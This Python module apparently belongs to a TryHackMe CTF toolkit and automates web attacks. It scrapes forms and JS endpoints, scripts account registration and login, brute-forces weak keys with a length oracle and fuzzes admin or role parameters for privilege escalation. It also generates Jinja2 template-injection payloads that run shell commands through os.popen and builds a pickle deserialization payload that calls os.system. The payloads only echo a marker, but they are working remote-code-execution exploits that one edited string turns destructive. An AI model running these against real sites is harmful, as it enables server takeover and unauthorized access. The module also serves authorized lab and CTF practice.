"""TryHackMe gap techniques (0.5.14): form discovery, JS endpoints,
register->login->cookie flow, SSTI Jinja cycler, pickle payloads,
weak-key response-length brute, priv-param fuzz, flag extraction.
Authorized labs/scope only; payloads are marker-only, never destructive.
"""
import base64, hashlib, itertools, json, pickle, re
from html.parser import HTMLParser
from urllib.parse import urljoin, urlparse

FLAG_RE = re.compile(r"(?:THM|HTB|FLAG|flag)\{[^}\s]{1,120}\}")

def extract_flags(text):
    return sorted(set(FLAG_RE.findall(text or "")))

class _Forms(HTMLParser):
    def __init__(self):
        super().__init__(); self.forms = []; self._f = None
    def handle_starttag(self, tag, attrs):
        a = dict(attrs)
        if tag == "form":
            self._f = {"action": a.get("action", ""), "method": a.get("method", "get").lower(),
                       "enctype": a.get("enctype", ""), "fields": []}
        elif tag in ("input", "select", "textarea") and self._f is not None:
            self._f["fields"].append({"name": a.get("name", ""), "type": a.get("type", tag),
                                      "value": a.get("value", ""), "hidden": a.get("type") == "hidden"})
    def handle_endtag(self, tag):
        if tag == "form" and self._f is not None:
            self.forms.append(self._f); self._f = None

def discover_forms(html, base_url=""):
    p = _Forms(); p.feed(html or "")
    for f in p.forms:
        f["action"] = urljoin(base_url, f["action"] or base_url)
        names = [x["name"].lower() for x in f["fields"]]
        f["kind"] = ("login" if any("pass" in n for n in names) and not any("confirm" in n or "email" in n for n in names)
                     else "register" if any("pass" in n for n in names)
                     else "search" if any("search" in n or n == "q" for n in names) else "generic")
    return p.forms

JS_ENDPOINT_RE = re.compile(r"""['"`](/(?:api|v\d|auth|admin|user|users|account|profile|notes?|flag|internal|graphql)[A-Za-z0-9_\-./{}:$]*)['"`]""")
FETCH_RE = re.compile(r"""(?:fetch|axios\.\w+|\$\.(?:get|post|ajax))\s*\(\s*['"`]([^'"`]+)['"`]""")

def extract_js_endpoints(js_text, base_url=""):
    eps = set(JS_ENDPOINT_RE.findall(js_text or "")) | set(FETCH_RE.findall(js_text or ""))
    out = []
    for e in sorted(eps):
        if e.startswith("http"):
            out.append(e)
        elif e.startswith("/"):
            out.append(urljoin(base_url, e))
    return sorted(set(out))

def register_login_flow(client, base_url, username, password, email=""):
    """Discover register+login forms, register test account, login, return cookie proof.
    client: bugbounty._Client-like with get/request and http cookies."""
    steps = []
    home = client.get(base_url)
    forms = discover_forms(home.text if home else "", base_url)
    steps.append({"step": "discover", "forms": [f["kind"] for f in forms]})
    def fill(form):
        data = {}
        for fld in form["fields"]:
            n = fld["name"].lower()
            if not fld["name"]: continue
            if "pass" in n or "confirm" in n: data[fld["name"]] = password
            elif "email" in n: data[fld["name"]] = email or f"{username}@example.com"
            elif "user" in n or "name" in n: data[fld["name"]] = username
            elif fld["hidden"]: data[fld["name"]] = fld["value"]
            else: data[fld["name"]] = username
        return data
    for kind in ("register", "login"):
        form = next((f for f in forms if f["kind"] == kind), None)
        if not form:
            # common paths fallback
            for path in ("/register", "/signup") if kind == "register" else ("/login", "/signin"):
                r = client.get(urljoin(base_url, path))
                if r and r.status_code == 200:
                    form = next((f for f in discover_forms(r.text, base_url) if f["kind"] == kind), None)
                    if form: break
        if not form:
            steps.append({"step": kind, "ok": False, "note": "form not found"}); continue
        r = client.request("POST", form["action"], data=fill(form))
        steps.append({"step": kind, "ok": bool(r and r.status_code < 400),
                      "status": r.status_code if r else None,
                      "flags": extract_flags(r.text if r else "")})
    cookies = dict(client.http.cookies) if hasattr(client, "http") else {}
    return {"steps": steps, "cookie_names": sorted(cookies.keys()),
            "logged_in": bool(cookies)}

# ---------------------------------------------------------- payload generators (marker only)
def ssti_jinja_payloads(marker="itachi_ssti"):
    """Jinja2 SSTI incl. cycler/joiner/namespace/config gadgets; arithmetic proof first."""
    return [
        "{{7*7}}", "${7*7}", "#{7*7}", "{{7*'7'}}",
        "{{cycler.__init__.__globals__.os.popen('echo " + marker + "').read()}}",
        "{{joiner.__init__.__globals__.os.popen('echo " + marker + "').read()}}",
        "{{namespace.__init__.__globals__.os.popen('echo " + marker + "').read()}}",
        "{{config.__class__.__init__.__globals__['os'].popen('echo " + marker + "').read()}}",
        "{{''.__class__.__mro__[1].__subclasses__()}}",
        "{{request.application.__globals__.__builtins__.__import__('os').popen('echo " + marker + "').read()}}",
    ]

class _MarkerPickle:
    def __reduce__(self):
        import os
        return (os.system, ("echo itachi_pickle_marker",))

def pickle_payloads():
    raw = pickle.dumps(_MarkerPickle())
    return {"raw_b64": base64.b64encode(raw).decode(),
            "hex": raw.hex(),
            "note": "Marker-only os.system echo; use only on authorized lab deserialization endpoints"}

def weak_key_brute(oracle, charset="abcdefghijklmnopqrstuvwxyz0123456789", key_len=4, max_tries=20000):
    """Response-length oracle brute for weak shared keys (OWASP Insecure Data style).
    oracle(candidate)->response length; correct key changes length (decrypt success)."""
    baseline = oracle("~" * key_len)
    tries = 0
    # length-oracle per position when oracle supports prefix probing, else bounded full search
    for cand_tuple in itertools.product(charset, repeat=key_len):
        if tries >= max_tries: break
        cand = "".join(cand_tuple); tries += 1
        if oracle(cand) != baseline:
            return {"key": cand, "tries": tries, "baseline_len": baseline}
    return {"key": None, "tries": tries, "baseline_len": baseline,
            "note": "Not found within bound; increase charset/key_len or use length-prefix oracle"}

def weak_key_length_oracle(ciphertext_len_fn, charset="abcdefghijklmnopqrstuvwxyz0123456789", key_len=4):
    """Faster: each correct char shrinks/changes response; greedy per position."""
    key, tries = "", 0
    for pos in range(key_len):
        best, best_len = None, None
        for ch in charset:
            tries += 1
            length = ciphertext_len_fn(key + ch + "a" * (key_len - pos - 1))
            if best_len is None or length < best_len:
                best, best_len = ch, length
        key += best
    return {"key": key, "tries": tries}

PRIV_PARAMS = ["isadmin", "is_admin", "admin", "isAdmin", "role", "user_role",
               "privilege", "privileged", "level", "access_level", "is_staff",
               "staff", "superuser", "is_superuser", "group", "type", "account_type"]
PRIV_VALUES = ["1", "true", "True", "yes", "admin", "administrator", "superuser", "staff", "2", "99"]

def priv_param_variants(base_data=None):
    base = dict(base_data or {})
    return [{**base, p: v} for p in PRIV_PARAMS for v in PRIV_VALUES]

def fuzz_priv_params(client, url, base_data=None, success_markers=("admin", "flag", "dashboard")):
    """Broken Access Control: register/update with priv params, check elevation."""
    hits = []
    baseline = client.request("POST", url, data=dict(base_data or {}))
    base_len = len(baseline.text) if baseline else 0
    for variant in priv_param_variants(base_data):
        r = client.request("POST", url, data=variant)
        if not r: continue
        body = r.text.lower()
        flags = extract_flags(r.text)
        elevated = flags or (r.status_code < 400 and len(r.text) != base_len
                             and any(m in body for m in success_markers))
        if elevated:
            param = [k for k in variant if k not in (base_data or {})][0]
            hits.append({"param": param, "value": variant[param], "status": r.status_code,
                         "flags": flags, "evidence": f"POST {url} {param}={variant[param]} -> {r.status_code} len {len(r.text)} vs baseline {base_len}"})
            break  # one proof is enough
    return hits
